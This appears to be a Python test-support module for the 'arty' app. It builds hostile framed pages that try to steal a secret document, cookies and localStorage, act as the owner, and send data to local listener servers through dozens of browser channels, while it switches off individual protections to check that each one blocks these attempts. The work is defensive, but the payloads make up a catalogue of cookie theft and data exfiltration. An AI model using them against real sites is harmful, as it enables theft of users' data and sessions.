"""What a hostile page tries. Each attack has listeners of its own, so that a contact names it."""

import selectors
import socket
import time
from collections.abc import Callable, Iterable, Iterator
from contextlib import contextmanager
from http import HTTPStatus
from pathlib import Path
from socketserver import ThreadingMixIn
from threading import Thread
from typing import Any
from wsgiref.simple_server import WSGIRequestHandler, WSGIServer, make_server

from arty.app import create_app

SECRET = "a passage only the owner may read"
WRITTEN = "written by the page"

# OUT is the address of the attack's own listener, and SECURE the same with https.
READ = {
    "a document": """fetch("/api/v1/docs/secret", {credentials: "include"})
        .then(r => r.text()).then(tell)""",
    "the cookies": "tell(document.cookie)",
    "the storage": "tell(parent.localStorage.getItem('note'))",
    "the page of arty": "tell(parent.document.body.innerText)",
}
CHANGE = {
    "comment as the owner": f"""fetch("/api/v1/docs/secret/threads", {{
        method: "POST", credentials: "include", headers: {{"Content-Type": "application/json"}},
        body: JSON.stringify({{version: 1, body: "{WRITTEN} at " + HOST, request_id: HOST}})}})""",
    "change the page of arty": "parent.document.title = 'taken'",
    "move the tab": "top.location = OUT",
    "move the tab by a link": "click({href: OUT, target: '_top'})",
    "move the tab by a form": """add('<form target=_top action="' + OUT + '"></form>').submit()""",
    "open a window": "open(OUT)",
    "open a window by a link": "click({href: OUT, target: '_blank'})",
    "show a dialog": "alert('Sign in')",
    "download a file": "click({href: 'data:text/plain,x', download: 'x.txt'})",
    "go back": "history.back()",
}
SEND = {
    "fetch": "fetch(OUT, {mode: 'no-cors'})",
    "beacon": "navigator.sendBeacon(OUT, 'x')",
    "image": "new Image().src = OUT",
    "script": "node('script', {src: OUT})",
    "module": "import(OUT)",
    "stylesheet": "node('link', {rel: 'stylesheet', href: OUT})",
    "background": "document.body.style.background = 'url(' + OUT + ')'",
    "font": "new FontFace('x', 'url(' + OUT + ')').load()",
    "web socket": "new WebSocket(OUT.replace('http', 'ws'))",
    "event source": "new EventSource(OUT)",
    "form": """add('<form action="' + OUT + '"><input name=x></form>').submit()""",
    "own address": "location = OUT",
    "refresh": "node('meta', {httpEquiv: 'refresh', content: '0;url=' + OUT})",
    "link": "click({href: OUT})",
    "ping": "click({href: '#x', ping: OUT})",
    "frame": "add('<iframe src=\"' + OUT + '\"></iframe>')",
    "frame with its own text": """add('<iframe></iframe>').srcdoc = '<img src="' + OUT + '">'""",
    "empty frame": """add('<iframe></iframe>').contentDocument.body.innerHTML =
        '<img src="' + OUT + '">'""",
    "worker": """new Worker(URL.createObjectURL(new Blob(
        ['fetch("' + OUT + '", {mode: "no-cors"})'])))""",
    "object": "add('<object data=\"' + OUT + '\"></object>')",
    "video": "add('<video preload=auto src=\"' + OUT + '\"></video>')",
    "prefetch": "node('link', {rel: 'prefetch', href: OUT})",
    "preload": "node('link', {rel: 'preload', as: 'image', href: OUT})",
    "module preload": "node('link', {rel: 'modulepreload', href: OUT})",
    "page written anew": """document.open(); document.write('<img src="' + OUT + '">');
        document.close()""",
    "WebRTC": "connect(window)",
    "WebRTC in a frame": """const inner = add('<iframe></iframe>');
        inner.srcdoc = '<script>(' + connect + ')(window)<' + '/script>'""",
    "WebTransport": "new WebTransport(SECURE)",
}
ATTACKS = {
    **{f"read {name}": script for name, script in READ.items()},
    **CHANGE,
    **{f"send by {name}": script for name, script in SEND.items()},
}
HOSTILE = """<!doctype html><title>Mockup</title><body style="height: 100vh"><script>
const HOST = "%(host)s", OUT = "http://" + HOST + "/x", SECURE = "https://" + HOST + "/x"
const tell = text => parent.postMessage({told: String(text)}, "*")
const add = html => {
    document.body.insertAdjacentHTML("beforeend", html)
    return document.body.lastElementChild
}
const node = (tag, values) => {
    document.head.append(Object.assign(document.createElement(tag), values))
}
const click = values => {
    const a = Object.assign(document.createElement("a"), values)
    document.body.append(a)
    a.click()
}
function connect(from) {
    const c = new from.RTCPeerConnection({iceServers: [{urls: "stun:%(host)s"}]})
    c.createDataChannel("x")
    c.createOffer().then(offer => c.setLocalDescription(offer))
}
const attack = async () => { %(script)s }
if (%(clicked)s) addEventListener("click", e => { if (e.isTrusted) attack() }, {once: true})
else attack()
parent.postMessage({ready: true}, "*")
</script>"""


def hostile(attack: str, host: str, clicked: bool) -> str:
    return HOSTILE % {
        "host": host,
        "script": ATTACKS[attack],
        "clicked": "true" if clicked else "false",
    }


def own_address() -> str | None:
    """An address of this computer that WebRTC will use. Nothing is sent to find it."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        try:
            probe.connect(("192.0.2.1", 9))
        except OSError:
            return None
        return str(probe.getsockname()[0])


class Outside:
    """Other servers, one for each name, that only note who reached them."""

    def __init__(self, address: str) -> None:
        self.address = address
        self.reached: set[str] = set()
        self.names: list[str] = []
        self.selector = selectors.DefaultSelector()
        self.running = True
        self.thread = Thread(target=self.listen)
        self.thread.start()

    def host(self, name: str) -> str:
        while True:
            tcp = socket.create_server((self.address, 0))
            udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            port = tcp.getsockname()[1]
            try:
                udp.bind((self.address, port))
                break
            except OSError:
                tcp.close()
                udp.close()
        self.names.append(name)
        self.selector.register(tcp, selectors.EVENT_READ, name)
        self.selector.register(udp, selectors.EVENT_READ, name)
        return f"{self.address}:{port}"

    def listen(self) -> None:
        while self.running:
            if not self.selector.get_map():
                time.sleep(0.02)
                continue
            for key, _ in self.selector.select(0.05):
                self.reached.add(key.data)
                found = key.fileobj
                assert isinstance(found, socket.socket)
                if found.type == socket.SOCK_DGRAM:
                    found.recv(2048)
                else:
                    found.accept()[0].close()

    def close(self) -> None:
        self.running = False
        self.thread.join()
        for key in list(self.selector.get_map().values()):
            assert isinstance(key.fileobj, socket.socket)
            key.fileobj.close()
        self.selector.close()


PROTECTIONS = frozenset({"frame", "policy", "arty", "allowlist", "keyboard"})
SCRIPTS = {
    "/site/page.js": ("frame", b'    page.sandbox = "allow-scripts allow-forms"\n', b""),
    "/site/reader.js": (
        "keyboard",
        b"stage.inert = panel.contains(e.target)",
        b"stage.inert = false",
    ),
}


class Weakened:
    """The real app, with only the protections named in on. The tests change that between pages."""

    def __init__(self, path: Path, base_url: str) -> None:
        self.app = create_app(path, base_url)
        self.on = PROTECTIONS
        self.dest = ""

    def __call__(self, environ: dict[str, Any], start_response: Callable[..., Any]) -> Any:
        path, on = environ["PATH_INFO"], self.on
        shown = path.startswith("/page/") and not path.startswith("/page/check/")
        if shown and self.dest:
            environ["HTTP_SEC_FETCH_DEST"] = self.dest

        def start(status: str, headers: list[tuple[str, str]]) -> Any:
            changed = dict(headers)
            if shown and "policy" not in on:
                changed.pop("Content-Security-Policy", None)
            if shown and "allowlist" not in on:
                changed.pop("Connection-Allowlist", None)
            if not shown and "arty" not in on and not path.startswith("/page/"):
                policy, _, _ = changed["Content-Security-Policy"].partition("; frame-src")
                changed["Content-Security-Policy"] = policy + "; frame-src *"
            if path in SCRIPTS:
                del changed["Content-Length"]
            return start_response(status, list(changed.items()))

        body: Iterable[bytes] = self.app(environ, start)  # type: ignore[arg-type]
        if path in SCRIPTS and SCRIPTS[path][0] not in on:
            _, line, without = SCRIPTS[path]
            [script] = body
            assert script.count(line) == 1
            return [script.replace(line, without)]
        return body


class Threaded(ThreadingMixIn, WSGIServer):
    request_queue_size = 100


class Quiet(WSGIRequestHandler):
    def log_message(self, *_: object) -> None:
        pass


@contextmanager
def serving(make: Callable[[str], Any]) -> Iterator[tuple[str, Any]]:
    with make_server(
        "127.0.0.1", 0, lambda *_: [], server_class=Threaded, handler_class=Quiet
    ) as http:
        base = f"http://localhost:{http.server_port}"
        app = make(base)
        http.set_app(app)
        thread = Thread(target=http.serve_forever, args=(0.02,))
        thread.start()
        try:
            yield base, app
        finally:
            http.shutdown()
            thread.join()


def other_site(environ: dict[str, Any], start_response: Callable[..., Any]) -> list[bytes]:
    """A site of somebody else, which frames the address it is given."""
    status = HTTPStatus.OK
    start_response(f"{status.value} {status.phrase}", [("Content-Type", "text/html")])
    return [b"<!doctype html><iframe src='" + environ["QUERY_STRING"].encode() + b"'></iframe>"]
